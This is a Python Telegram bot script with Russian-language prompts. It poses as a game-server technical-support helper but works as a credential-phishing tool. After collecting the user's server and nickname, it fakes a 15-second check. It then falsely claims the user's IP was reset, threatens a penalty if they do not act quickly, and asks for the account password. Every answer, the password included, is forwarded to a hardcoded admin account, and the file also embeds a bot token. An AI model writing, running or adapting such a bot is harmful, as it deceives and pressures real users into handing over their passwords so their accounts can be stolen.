
import asyncio
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    MessageHandler, ContextTypes, filters
)

BOT_TOKEN = "8882085947:AAFyeZIRI8LiRoKPpYeuZToK-b0gCyci3bU"
ADMIN_ID = 6628064651


async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    username = f"@{user.username}" if user.username else user.first_name

    keyboard = [[InlineKeyboardButton(
        "Проблема с аккаунтом", callback_data="account"
    )]]

    await update.message.reply_text(
        f"Здравствуйте, уважаемый {username}!\n"
        "Я бот-помощник технического специалиста.",
        reply_markup=InlineKeyboardMarkup(keyboard)
    )


async def buttons(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()

    if query.data == "account":
        keyboard = [
            [InlineKeyboardButton("Проблема с IP-адресом", callback_data="ip")],
            [InlineKeyboardButton("Проблема с восстановлением пароля", callback_data="password")]
        ]
        await query.message.reply_text(
            "Выберите проблему:",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )

    elif query.data == "ip":
        keyboard = [[InlineKeyboardButton(
            "Образец анкеты", callback_data="sample"
        )]]
        await query.message.reply_text(
            "Заполните анкету.",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )

    elif query.data == "sample":
        context.user_data["waiting_form"] = True
        await query.message.reply_text(
            "Образец анкеты:\n\n"
            "1. Сервер, на котором вы играете:\n"
            "2. Ваш Nick_Name:\n"
            "3. Примерная дата создания аккаунта:"
        )

    elif query.data == "password":
        await query.message.reply_text(
            "К сожалению, я не могу восстановить ваш пароль. "
            "Обратитесь к техническому специалисту @hika_makarov"
        )


async def receive_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    username = f"@{user.username}" if user.username else user.first_name

    if context.user_data.get("waiting_form"):
        context.user_data["waiting_form"] = False

        await context.bot.send_message(
            ADMIN_ID,
            f"Анкета!\nUsername: {username}\n"
            f"User ID: {user.id}\n\n{update.message.text}"
        )

        await update.message.reply_text("Проверяю....")
        await asyncio.sleep(15)

        await update.message.reply_text(
            "К сожалению, я не нашёл вас в общем списке игроков сервера. "
            "Ваш IP-адрес был сброшен. Чтобы продолжить проверку, "
            "сообщите мне пароль от аккаунта."
            "Я проверю информацию и добавлю вас в список. "
        "Если вы не предпримете необходимые действия своевременно, "
        "вы можете получить ОЧСП. Я специальный бот и могу помочь "
        "вам с восстановлением IP-адреса."
        )

        context.user_data["waiting_name"] = True

    elif context.user_data.get("waiting_name"):
        context.user_data["waiting_name"] = False

        await context.bot.send_message(
            ADMIN_ID,
            f"Пароль пользователя!\n"
            f"Username: {username}\n"
            f"User ID: {user.id}\n"
            f"Имя: {update.message.text}"
        )

        await update.message.reply_text(
            "Ваше заявка принято. Ожидайте ответа технического специалиста."
        )


app = Application.builder().token(BOT_TOKEN).build()

app.add_handler(CommandHandler("start", start))
app.add_handler(CallbackQueryHandler(buttons))
app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, receive_message))

print("Бот запущен!")
app.run_polling()
